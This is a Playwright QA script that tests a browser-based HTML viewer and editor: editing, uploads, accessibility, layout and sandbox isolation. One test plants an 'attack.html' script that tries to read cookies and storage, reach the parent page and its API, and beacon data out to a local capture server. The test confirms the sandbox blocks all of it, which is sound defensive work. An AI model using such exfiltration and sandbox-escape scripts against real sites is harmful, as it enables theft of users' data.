/**
 * Browser checks for /tools/html-viewer. See scripts/qa/README.md.
 *
 *   QA_ORIGIN=http://127.0.0.1:3100 node scripts/qa/html-viewer.mjs
 *   QA_CHANNEL=chrome uses an installed browser. QA_CASE filters by name. QA_SHOTS=folder saves screenshots.
 */
import assert from "node:assert/strict";
import { mkdirSync } from "node:fs";
import { readFile } from "node:fs/promises";
import http from "node:http";
import path from "node:path";
import { AxeBuilder } from "@axe-core/playwright";
import playwright from "playwright";

const origin = process.env.QA_ORIGIN ?? "http://127.0.0.1:3100";
const url = new URL("/tools/html-viewer", origin).href;
const shots = process.env.QA_SHOTS;
const engine = process.env.QA_BROWSER ?? "chromium";
if (shots) mkdirSync(shots, { recursive: true });
const cases = [];
const test = (name, run, options = {}) => cases.push({ name, run, options });
const phone = { viewport: { width: 375, height: 812 } };

const button = (page, name) => page.getByRole("button", { name, exact: true });
const editorOf = (page) => page.locator(".monaco-editor").first();
const outer = (page) => page.frameLocator('iframe[title="Preview of your HTML"]');
const inner = (page) => outer(page).frameLocator("iframe");
const says = (page, text) => page.locator("#tool-workspace").getByText(text).first().waitFor();
const code = (page) => page.evaluate(() => window.monaco.editor.getModels()[0].getValue());
const permission = (page, name) => page.getByRole("checkbox", { name, exact: true });
// Cases run side by side but share one clipboard, so only one may use it at a time.
let clipboard = Promise.resolve();
function withClipboard(run) {
  const result = clipboard.then(run);
  clipboard = result.catch(() => {});
  return result;
}
/** A real paste event through the clipboard. */
async function paste(page, text, { all = false } = {}) {
  await editorOf(page).click();
  if (all) await page.keyboard.press("ControlOrMeta+a");
  await withClipboard(async () => {
    await page.evaluate((value) => navigator.clipboard.writeText(value), text);
    await page.keyboard.press("ControlOrMeta+v");
    await page.waitForFunction((value) => window.monaco.editor.getModels()[0].getValue().replace(/\r/g, "").includes(value), text);
  });
}
const upload = (page, name, body) => page.locator("#tool-workspace input[type=file]").setInputFiles({ name, mimeType: "text/html", buffer: Buffer.from(body) });
async function sample(page, name) {
  await button(page, "Samples").click();
  await page.getByRole("list", { name: "Samples" }).getByRole("button", { name }).click();
}
async function download(page) {
  const [file] = await Promise.all([page.waitForEvent("download"), button(page, "Download").click()]);
  return { name: file.suggestedFilename(), path: await file.path(), body: await readFile(await file.path(), "utf8") };
}

// Counts every request that gets out of a preview.
const hits = [];
const outside = http.createServer((request, response) => { hits.push(request.url); response.end("x"); });
await new Promise((resolve) => outside.listen(0, "127.0.0.1", resolve));
const remote = `http://127.0.0.1:${outside.address().port}`;
const hitsFor = (tag) => hits.filter((hit) => hit.includes(tag));

test("starts empty, without taking focus, and offers a sample", async (page) => {
  await says(page, "Your page will appear here");
  assert.equal(await page.evaluate(() => document.activeElement?.tagName), "BODY");
  await button(page, "Load a sample").click();
  await inner(page).getByRole("heading", { name: "Hello World!" }).waitFor();
});

test("pastes a fragment and updates the preview while typing", async (page) => {
  await paste(page, "<p>First words</p>");
  await inner(page).getByText("First words").waitFor();
  await page.keyboard.type("<h2>Typed later</h2>");
  await inner(page).getByRole("heading", { name: "Typed later" }).waitFor();
});

test("renders a complete document as one document, with its own styles", async (page) => {
  await paste(page, '<!DOCTYPE html><html lang="fr" class="mine"><head><title>T</title><style>body{background:rgb(1,2,3)}p{color:red}</style></head><body data-own="1"><p style="font-size:30px">Bonjour</p></body></html>');
  await inner(page).getByText("Bonjour").waitFor();
  const seen = await inner(page).locator("html").evaluate((html) => ({
    lang: html.lang, name: html.className, bodies: document.querySelectorAll("body").length, own: document.body.dataset.own,
    background: getComputedStyle(document.body).backgroundColor, mode: document.compatMode,
    color: getComputedStyle(document.querySelector("p")).color, size: getComputedStyle(document.querySelector("p")).fontSize,
  }));
  assert.deepEqual(seen, { lang: "fr", name: "mine", bodies: 1, own: "1", background: "rgb(1, 2, 3)", mode: "CSS1Compat", color: "rgb(255, 0, 0)", size: "30px" });
});

test("shows Arabic right to left", async (page) => {
  await paste(page, '<div dir="rtl" lang="ar"><h1>مرحبا بالعالم</h1></div>');
  const heading = inner(page).getByRole("heading", { name: "مرحبا بالعالم" });
  await heading.waitFor();
  assert.equal(await heading.evaluate((node) => getComputedStyle(node).direction), "rtl");
  const file = await download(page);
  assert(file.body.includes("مرحبا بالعالم") && file.body.includes('charset="utf-8"'));
});

test("copes with malformed HTML", async (page) => {
  await paste(page, '<div><p>Broken <b>bold<table><td>cell</div></iframe></script>"><!-- open');
  await inner(page).getByText("cell").waitFor();
  assert.equal(await page.locator("iframe").count(), 1);
});

test("opens .html and .htm files and explains the ones it cannot open", async (page) => {
  await upload(page, "first.html", "<h1>From a file</h1>");
  await inner(page).getByRole("heading", { name: "From a file" }).waitFor();
  await says(page, "Opened “first.html”.");
  await upload(page, "second.HTM", "<h1>Second file</h1>");
  await inner(page).getByRole("heading", { name: "Second file" }).waitFor();
  assert.equal((await download(page)).name, "second.HTM");
  for (const [name, body, message] of [
    ["photo.png", "x", "is not an HTML file"], ["empty.html", "", "is empty"],
    ["binary.html", "a\0b", "does not contain text"], ["big.html", "a".repeat(5 * 1024 * 1024 + 1), "The limit is 5 MB"],
  ]) {
    await upload(page, name, body);
    await page.getByRole("alert").filter({ hasText: message }).waitFor();
  }
  assert.equal(await code(page), "<h1>Second file</h1>");
});

test("opens a file dropped on the editor", async (page) => {
  const data = await page.evaluateHandle(() => {
    const transfer = new DataTransfer();
    transfer.items.add(new File(["<h1>Dropped</h1>"], "drop.html", { type: "text/html" }));
    return transfer;
  });
  await editorOf(page).dispatchEvent("dragover", { dataTransfer: data });
  await editorOf(page).dispatchEvent("drop", { dataTransfer: data });
  await inner(page).getByRole("heading", { name: "Dropped" }).waitFor();
});

test("handles a file close to the size limit", async (page) => {
  await upload(page, "large.html", `<h1>Large</h1>${"<p>Some ordinary words in a paragraph.</p>\n".repeat(110_000)}`);
  await inner(page).getByRole("heading", { name: "Large" }).waitFor({ timeout: 25_000 });
});

test("formats code without changing how it looks", async (page) => {
  const source = '<!DOCTYPE html><html><head><style>p{color:#333;margin:0}pre{margin:0}</style></head><body><div><p>One <b>bold</b><i>joined</i> word</p><pre>  keep\n    this</pre><textarea>  a\n b</textarea><ul><li>x</li><li>y</li></ul></div></body></html>';
  await paste(page, source);
  await inner(page).getByText("joined").waitFor();
  const before = await inner(page).locator("body").screenshot({ animations: "disabled", caret: "hide" });
  await button(page, "Format").click();
  await says(page, "Code formatted.");
  assert((await code(page)).split("\n").length > source.split("\n").length + 5);
  await page.waitForTimeout(900);
  assert.deepEqual(await inner(page).locator("body").screenshot({ animations: "disabled", caret: "hide" }), before);
  assert.equal(await inner(page).locator("pre").textContent(), "  keep\n    this");
  await button(page, "Undo").click();
  assert.equal((await code(page)).replace(/\r/g, ""), source);
  await button(page, "Redo").click();
  assert.notEqual((await code(page)).replace(/\r/g, ""), source);
});

test("copies, and downloads a file that opens on its own", async (page) => {
  await paste(page, "<h1>Café</h1>");
  await inner(page).getByRole("heading").waitFor();
  await withClipboard(async () => {
    await page.evaluate(() => navigator.clipboard.writeText("other"));
    await button(page, "Copy").click();
    await says(page, "HTML copied.");
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), "<h1>Café</h1>");
  });
  const file = await download(page);
  assert.equal(file.name, "my-page.html");
  const opened = await page.context().newPage();
  await opened.setContent(file.body);
  assert.equal(await opened.getByRole("heading").textContent(), "Café");
  assert.equal(await opened.evaluate(() => document.compatMode), "CSS1Compat");
  await upload(page, "again.html", file.body);
  await inner(page).getByRole("heading", { name: "Café" }).waitFor();
});

for (const [name, visible] of [["Hello World", "Hello World!"], ["Simple article", "Growing herbs on a windowsill"], ["Product card", "Clay table lamp"], ["Contact form", "Get in touch"], ["SVG picture", "Try changing a fill colour"], ["Interactive button", "You have not clicked yet."]]) {
  test(`sample works: ${name}`, async (page) => {
    await sample(page, name);
    await inner(page).getByText(visible).first().waitFor();
    const frame = page.frames().at(-1);
    assert(await frame.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "fits its frame");
    // The preview blocks axe, as it should, so check the sample as a page of its own.
    const alone = await page.context().newPage();
    await alone.setContent(await code(page));
    const { violations, passes } = await new AxeBuilder({ page: alone }).withTags(["wcag2a", "wcag2aa", "wcag21aa", "wcag22aa"]).analyze();
    assert(passes.length > 0, "axe ran");
    assert.deepEqual(violations.map(({ id }) => id).filter((id) => name !== "SVG picture" && name !== "Product card" || !["html-has-lang", "document-title"].includes(id)), []);
  });
}

test("asks before losing work, and only then", async (page) => {
  await sample(page, "Hello World");
  await sample(page, "Product card");
  await inner(page).getByText("Clay table lamp").waitFor();
  assert.equal(await page.getByRole("dialog").count(), 0);
  await paste(page, "<p>My own work</p>", { all: true });
  await inner(page).getByText("My own work").waitFor();
  await button(page, "Clear").click();
  await page.getByRole("dialog", { name: "Clear your code?" }).waitFor();
  assert.equal(await page.evaluate(() => document.activeElement.textContent), "Keep my code");
  await page.keyboard.press("Escape");
  assert.equal(await code(page), "<p>My own work</p>");
  await upload(page, "other.html", "<p>Other</p>");
  await button(page, "Keep my code").click();
  assert.equal(await code(page), "<p>My own work</p>");
  await button(page, "Clear").click();
  await button(page, "Clear it").click();
  await says(page, "Your page will appear here");
  await button(page, "Undo").click();
  await inner(page).getByText("My own work").waitFor();
  await download(page);
  await button(page, "Clear").click();
  await says(page, "Your page will appear here");
});

test("keeps the code after a reload, with JavaScript off, and forgets it when cleared", async (page) => {
  await paste(page, "<p id=a>Kept</p><script>a.textContent='Ran'</script>");
  await permission(page, "Run JavaScript").check();
  await inner(page).getByText("Ran").waitFor();
  await page.reload();
  await inner(page).getByText("Kept").waitFor();
  assert.equal(await permission(page, "Run JavaScript").isChecked(), false);
  await button(page, "Clear").click();
  await button(page, "Clear it").click();
  await page.waitForTimeout(700);
  assert.equal(await page.evaluate(() => sessionStorage.getItem("darma:html-viewer:draft")), null);
});

test("runs JavaScript only when allowed, waits for Run, and turns off for a new page", async (page) => {
  await sample(page, "Interactive button");
  await says(page, "This page uses JavaScript, which is off.");
  await inner(page).getByRole("button", { name: "Click me" }).click();
  await inner(page).getByText("You have not clicked yet.").waitFor();
  await permission(page, "Run JavaScript").check();
  await inner(page).getByRole("button", { name: "Click me" }).click();
  await inner(page).getByText("You clicked once.").waitFor();
  await editorOf(page).click();
  await page.keyboard.press("ControlOrMeta+End");
  await page.keyboard.type("<p>Added</p>");
  await says(page, "Choose Run to update the preview.");
  assert.equal(await inner(page).getByText("Added").count(), 0);
  await button(page, "Run").click();
  await inner(page).getByText("Added").waitFor();
  await paste(page, "<p>New</p><script>document.body.append('BAD')</script>", { all: true });
  await inner(page).getByText("New").waitFor();
  assert.equal(await permission(page, "Run JavaScript").isChecked(), false);
  assert.equal(await inner(page).getByText("BAD").count(), 0);
});

test("lets a page handle its own form", async (page) => {
  await upload(page, "form.html", "<form><button>Go</button></form><p id=o></p><script>document.forms[0].onsubmit=(e)=>{e.preventDefault();o.textContent='Handled'}</script>");
  await permission(page, "Run JavaScript").check();
  await inner(page).getByRole("button", { name: "Go" }).click();
  await inner(page).getByText("Handled").waitFor();
});

const everything = (tag) => `<p>ready</p><img src="${remote}/${tag}/img"><link rel=stylesheet href="${remote}/${tag}/css"><link rel=preload as=image href="${remote}/${tag}/preload"><link rel=prefetch href="${remote}/${tag}/prefetch">
<style>@import "${remote}/${tag}/import";@font-face{font-family:x;src:url(${remote}/${tag}/font)}p{font-family:x;background:url(${remote}/${tag}/bg)}</style>
<iframe src="${remote}/${tag}/frame"></iframe><object data="${remote}/${tag}/object"></object><video src="${remote}/${tag}/video" poster="${remote}/${tag}/poster"></video><script src="${remote}/${tag}/script"></script>
<meta http-equiv=refresh content="0;url=${remote}/${tag}/refresh"><a id=l href="${remote}/${tag}/link">link</a><form action="${remote}/${tag}/form"><button id=s>send</button></form>`;

test("safe preview makes no request", async (page) => {
  await upload(page, "net.html", everything("safe"));
  await inner(page).getByText("ready").waitFor();
  await says(page, "are on other websites and are not loaded");
  await inner(page).locator("#s").click();
  await inner(page).locator("#l").click();
  await page.waitForTimeout(1200);
  assert.deepEqual(hitsFor("/safe/"), []);
  assert.equal(page.url(), url);
  await button(page, "Refresh").click();
  await inner(page).getByText("ready").waitFor();
});

test("running scripts cannot reach Darma or the network", async (page) => {
  await page.evaluate(() => { localStorage.setItem("private", "1"); document.cookie = "private=1"; });
  await upload(page, "attack.html", `<p id=o></p><script>
    const seen = {}; const attempt = (name, run) => { try { seen[name] = String(run()); } catch (error) { seen[name] = error.name; } };
    attempt("cookie", () => document.cookie); attempt("local", () => localStorage.length); attempt("session", () => sessionStorage.length);
    attempt("parent", () => parent.document.body); attempt("top", () => top.document.body); attempt("origin", () => origin);
    attempt("navigateTop", () => { top.location = "${remote}/attack/top"; }); attempt("popup", () => open("${remote}/attack/popup"));
    fetch("${remote}/attack/fetch").catch(() => {}); fetch("${origin}/api/me").then(() => { seen.api = "reached"; }, () => { seen.api = "blocked"; }).then(() => { o.textContent = JSON.stringify(seen); });
    new Image().src = "${remote}/attack/image"; try { new WebSocket("${remote.replace("http", "ws")}/attack/socket"); } catch {}
    try { navigator.sendBeacon("${remote}/attack/beacon"); } catch {}
    try { new Worker(URL.createObjectURL(new Blob(["fetch('${remote}/attack/worker')"]))); } catch {}
    const f = document.createElement("form"); f.action = "${remote}/attack/form"; document.body.append(f); setTimeout(() => f.submit(), 1200);
    setTimeout(() => { location = "${remote}/attack/self?data=1"; }, 1800);
  </script>`);
  await permission(page, "Run JavaScript").check();
  await inner(page).getByText("cookie").waitFor();
  assert.deepEqual(JSON.parse(await inner(page).locator("#o").textContent()), {
    cookie: "SecurityError", local: "SecurityError", session: "SecurityError", parent: "SecurityError", top: "SecurityError",
    origin: "null", navigateTop: "SecurityError", popup: "null", api: "blocked",
  });
  await page.waitForTimeout(2600);
  assert.deepEqual(hitsFor("/attack/"), []);
  assert.equal(page.url(), url);
  assert.equal(page.context().pages().length, 1);
}, { ignoreErrors: true });

test("loads https files only after permission", async (page) => {
  const asked = [];
  await page.context().route("https://assets.example/**", (route) => {
    asked.push(new URL(route.request().url()).pathname);
    const css = route.request().url().endsWith(".css");
    return route.fulfill({ contentType: css ? "text/css" : "text/javascript", body: css ? "p{color:rgb(0, 128, 0)}" : "document.body.append('Outside script')" });
  });
  await upload(page, "web.html", '<link rel=stylesheet href="https://assets.example/a.css"><p>Styled</p><script src="https://assets.example/a.js"></script>');
  await inner(page).getByText("Styled").waitFor();
  await page.waitForTimeout(400);
  assert.deepEqual(asked, []);
  await permission(page, "Load files from the web").check();
  const color = () => inner(page).getByText("Styled").evaluate((node) => getComputedStyle(node).color);
  await page.waitForTimeout(600);
  assert.equal(await color(), "rgb(0, 128, 0)");
  assert.deepEqual(asked, ["/a.css"]);
  await permission(page, "Run JavaScript").check();
  await inner(page).getByText("Outside script").waitFor();
});

test("explains files that sit next to the page", async (page) => {
  await paste(page, '<img src="images/photo.jpg" alt="A photo">');
  await says(page, "A single HTML file cannot reach images");
  await paste(page, '<a href="#b">Jump</a><p style="height:2000px"></p><p id="b">Below</p>', { all: true });
  await inner(page).getByText("Jump").click();
  await page.waitForTimeout(200);
  assert(await page.frames().at(-1).evaluate(() => scrollY > 500), "section links work inside the preview");
});

test("recovers from a script that never ends", async (page) => {
  await upload(page, "loop.html", "<p>Loop page</p><script>while(true){}</script>");
  await inner(page).getByText("Loop page").waitFor();
  await permission(page, "Run JavaScript").click({ noWaitAfter: true });
  await page.waitForTimeout(1500);
  const responsive = await Promise.race([page.evaluate(() => true), new Promise((resolve) => setTimeout(resolve, 3000, false))]);
  console.log(`INFO Darma stays responsive during an endless loop: ${responsive}`);
  if (responsive) {
    await permission(page, "Run JavaScript").click({ noWaitAfter: true });
    await inner(page).getByText("Loop page").waitFor();
  } else {
    await page.goto(url);
    await inner(page).getByText("Loop page").waitFor();
  }
});

test("full screen covers the page, keeps the running page, and is easy to leave", async (page) => {
  await sample(page, "Interactive button");
  await permission(page, "Run JavaScript").check();
  await inner(page).getByRole("button", { name: "Click me" }).click();
  await button(page, "Full screen").click();
  const exit = button(page, "Exit full screen");
  await exit.waitFor();
  await inner(page).getByText("You clicked once.").waitFor();
  const box = await page.getByRole("region", { name: "Full screen preview" }).boundingBox();
  assert.deepEqual([box.x, box.y, box.width, box.height], [0, 0, 1280, 900]);
  assert.equal(await page.evaluate(() => document.elementFromPoint(640, 20)?.closest("header.darma-site-header") === null), true);
  assert.equal(await page.evaluate(() => document.activeElement.textContent), "Exit full screen");
  assert.equal(await page.locator("header.darma-site-header").evaluate((node) => Boolean(node.closest("[inert]"))), true);
  if (shots) await page.screenshot({ path: path.join(shots, "fullscreen.png") });
  await page.keyboard.press("Escape");
  await button(page, "Full screen").waitFor();
  assert.equal(await page.locator("[inert]").count(), 0);
  assert.equal(await page.evaluate(() => document.activeElement.textContent), "Full screen");
  await button(page, "Full screen").click();
  await exit.click();
  await inner(page).getByText("You clicked once.").waitFor();
});

test("example cards load into the tool and protect work", async (page) => {
  await page.getByRole("button", { name: /Try example.*Preview styled HTML/ }).click();
  await inner(page).getByText("Clay table lamp").waitFor();
  await page.waitForTimeout(400);
  assert((await page.locator("#tool-workspace").boundingBox()).y > -5, "moved to the tool");
  await paste(page, "<p>Mine</p>", { all: true });
  await inner(page).getByText("Mine").waitFor();
  await page.getByRole("button", { name: /Try example.*Learn HTML/ }).click();
  await page.getByRole("dialog", { name: "Replace your code?" }).waitFor();
  await button(page, "Replace it").click();
  await inner(page).getByText("Hello World!").waitFor();
  await page.waitForTimeout(400);
  assert(Math.abs((await page.locator("#tool-workspace").boundingBox()).y) < 400, "moved to the tool after the dialog");
});

test("works with only a keyboard", async (page) => {
  await button(page, "Upload HTML").focus();
  await page.keyboard.press("Tab");
  await page.keyboard.press("Enter");
  await page.keyboard.press("Tab");
  await page.keyboard.press("Enter");
  await inner(page).getByText("Hello World!").waitFor();
  assert.equal(await page.evaluate(() => document.activeElement.textContent), "Samples");
  const stops = [];
  for (let index = 0; index < 8; index += 1) {
    await page.keyboard.press("Tab");
    stops.push(await page.evaluate(() => document.activeElement.textContent.slice(0, 12) || document.activeElement.className));
  }
  assert.deepEqual(stops.slice(0, 6), ["Undo", "Redo", "Format", "Copy", "Download", "Clear"]);
  await editorOf(page).click();
  await page.keyboard.press("Control+m");
  await page.keyboard.press("Tab");
  assert.equal(await page.evaluate(() => Boolean(document.activeElement.closest(".monaco-editor"))), false, "Tab leaves the editor");
});

test("still works when the code editor cannot load", async (page) => {
  await page.route("**/monaco/**", (route) => route.abort());
  await page.goto(url);
  const area = page.getByRole("textbox", { name: "HTML code" });
  await area.fill("<p>Plain editor</p>");
  await inner(page).getByText("Plain editor").waitFor();
}, { manual: true, ignoreErrors: true });

test("phone: switches between editor and preview", async (page) => {
  assert.equal(await page.evaluate(() => document.activeElement?.tagName), "BODY");
  await editorOf(page).waitFor();
  await sample(page, "Product card");
  await inner(page).getByText("Clay table lamp").waitFor();
  assert.equal(await editorOf(page).isVisible(), false);
  await button(page, "Full screen").click();
  await button(page, "Exit full screen").click();
  await button(page, "Editor").click();
  await editorOf(page).waitFor();
  for (const name of ["Undo", "Redo", "Format", "Copy", "Download", "Clear", "Editor", "Preview", "Upload HTML", "Samples"]) {
    const box = await button(page, name).boundingBox();
    assert(box.height >= 44 && box.x >= 0 && box.x + box.width <= 375, `${name} fits and is easy to tap`);
  }
  await button(page, "Format").click();
  await button(page, "Preview").click();
  await inner(page).getByText("Clay table lamp").waitFor();
}, { ...phone, touch: true });

for (const [width, height] of [[320, 640], [375, 812], [390, 844], [768, 1024], [1024, 768], [1440, 900]]) {
  for (const theme of ["light", "dark"]) {
    test(`layout and WCAG checks at ${width} pixels, ${theme}`, async (page) => {
      const scan = async (state) => {
        const width_ = await page.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
        assert(width_[0] <= width_[1], `${state}: page is ${width_[0]} wide in ${width_[1]}`);
        const { violations } = await new AxeBuilder({ page }).include("main").exclude(".monaco-editor").withTags(["wcag2a", "wcag2aa", "wcag21a", "wcag21aa", "wcag22aa"]).analyze();
        assert.deepEqual(violations.map((v) => `${state}: ${v.id} ${v.nodes[0].target}`), []);
      };
      await editorOf(page).waitFor();
      assert.equal(await editorOf(page).evaluate((node) => node.classList.contains("vs-dark")), theme === "dark");
      await scan("empty");
      if (shots) await page.screenshot({ path: path.join(shots, `${width}-${theme}-empty.png`) });
      await sample(page, "Interactive button");
      await inner(page).getByText("You have not clicked yet.").waitFor();
      await scan("sample");
      if (shots) await page.screenshot({ path: path.join(shots, `${width}-${theme}.png`) });
      if (shots && theme === "light") await page.screenshot({ path: path.join(shots, `${width}-full.png`), fullPage: true });
      if (width < 1024) {
        await button(page, "Editor").click();
        if (shots) await page.screenshot({ path: path.join(shots, `${width}-${theme}-editor.png`) });
      } else {
        const [left, right] = await Promise.all(["HTML editor", "Preview"].map((name) => page.getByRole("region", { name, exact: true }).boundingBox()));
        assert(left.x + left.width <= right.x && Math.abs(left.y - right.y) < 1, "editor left, preview right");
      }
    }, { theme, viewport: { width, height } });
  }
}

test("says what it does before any script runs", async (page) => {
  const { load } = await import("cheerio");
  const $ = load(await (await page.request.get(url)).text());
  assert.equal($("h1").length, 1);
  assert.equal($("h1").text(), "HTML Viewer");
  assert.equal($("title").first().text(), "Free Online HTML Viewer & Editor with Live Preview | Darma");
  assert.match($('meta[name="description"]').attr("content"), /^Paste, edit, format or upload HTML files/);
  assert.match($('link[rel="canonical"]').attr("href"), /\/tools\/html-viewer$/);
  for (const name of ['meta[property="og:title"]', 'meta[property="og:image"]', 'meta[name="twitter:title"]', 'meta[name="twitter:image"]']) assert($(name).attr("content"), name);
  const headings = $("h2").map((_, node) => $(node).text()).get();
  for (const heading of ["What can I use this HTML viewer for?", "How to use the HTML Viewer", "Supported HTML features", "Questions"]) assert(headings.includes(heading), heading);
  assert($('script[type="application/ld+json"]').get().some((node) => JSON.parse($(node).text())["@type"] === "WebApplication"));
  const sitemap = await (await page.request.get(new URL("/sitemap.xml", origin).href)).text();
  assert(sitemap.includes("/tools/html-viewer</loc>"));
}, { manual: true });

test("sends no HTML to a server", async (page) => {
  const sent = [];
  page.on("request", (request) => { if ((request.postData() ?? "").includes("private-words") || request.url().includes("private-words")) sent.push(request.url()); });
  await upload(page, "private-words.html", "<p>private-words</p>");
  await inner(page).getByText("private-words").waitFor();
  await button(page, "Format").click();
  await download(page);
  await page.waitForTimeout(500);
  assert.deepEqual(sent, []);
});

const queue = cases.filter(({ name }) => !process.env.QA_CASE || new RegExp(process.env.QA_CASE).test(name));
const browser = await playwright[engine].launch({ channel: process.env.QA_CHANNEL });
let failed = 0;
let passed = 0;
await Promise.all(Array.from({ length: Number(process.env.QA_WORKERS ?? 4) }, async () => {
  for (let item = queue.shift(); item; item = queue.shift()) {
    const { theme = "light", viewport = { width: 1280, height: 900 }, touch = false } = item.options;
    const context = await browser.newContext({ viewport, hasTouch: touch, colorScheme: theme, reducedMotion: "reduce", acceptDownloads: true, permissions: engine === "chromium" ? ["clipboard-read", "clipboard-write"] : [] });
    await context.addCookies([{ name: "theme", value: theme, url: origin }]);
    const page = await context.newPage();
    page.setDefaultTimeout(10_000);
    const errors = [];
    page.on("pageerror", (error) => errors.push(error.message));
    try {
      if (!item.options.manual) {
        await page.goto(url, { waitUntil: "load", timeout: 30_000 });
        if (viewport.width >= 1024 || touch) await editorOf(page).waitFor({ timeout: 20_000 });
      }
      await item.run(page);
      if (!item.options.ignoreErrors) assert.deepEqual(errors, []);
      passed += 1;
      console.log(`PASS ${item.name}`);
    } catch (error) {
      failed += 1;
      console.log(`FAIL ${item.name}\n     ${String(error).slice(0, 700)}`);
      if (shots) await page.screenshot({ path: path.join(shots, `FAIL-${item.name.replace(/\W+/g, "-").slice(0, 50)}.png`) }).catch(() => {});
    } finally {
      await context.close().catch(() => {});
    }
  }
}));
await browser.close();
outside.close();
console.log(`${passed} passed, ${failed} failed`);
process.exitCode = failed ? 1 : 0;
